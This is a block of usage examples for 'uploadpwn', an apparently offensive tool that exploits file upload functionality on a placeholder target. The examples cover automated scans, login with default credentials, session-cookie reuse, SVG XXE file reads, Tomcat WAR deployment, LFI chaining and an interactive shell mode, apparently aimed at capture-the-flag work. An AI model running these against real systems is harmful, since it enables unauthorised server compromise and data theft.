═══ EXAMPLES ═══════════════════════════════════════════════════════════════

  # Auto-detect everything, run full scan
  uploadpwn -t http://TARGET:PORT --all

  # Specific upload endpoint + field
  uploadpwn -t http://TARGET -e /upload.php --field fileToUpload

  # With login
  uploadpwn -t http://TARGET --login /login.php --user admin --pass admin

  # Login → navigate → upload page
  uploadpwn -t http://TARGET --login /login.php --user admin --pass admin \
    --nav /dashboard --upload-page /profile/settings --field avatar

  # Cookie-based auth (already have session)
  uploadpwn -t http://TARGET --cookie "PHPSESSID=abc123" --all

  # SVG XXE — read flag
  uploadpwn -t http://TARGET --svg-read /flag.txt

  # Full scan targeting IIS specifically
  uploadpwn -t http://TARGET --all --server-type asp

  # WAR deployment against Tomcat
  uploadpwn -t http://TARGET --war

  # LFI chaining (upload dir not web-accessible)
  uploadpwn -t http://TARGET --lfi

  # Everything + interactive shell
  uploadpwn -t http://TARGET --all --interactive -v

  # With proxy (Burp Suite)
  uploadpwn -t http://TARGET --all --proxy http://127.0.0.1:8080
═══════════════════════════════════════════════════════════════════════════
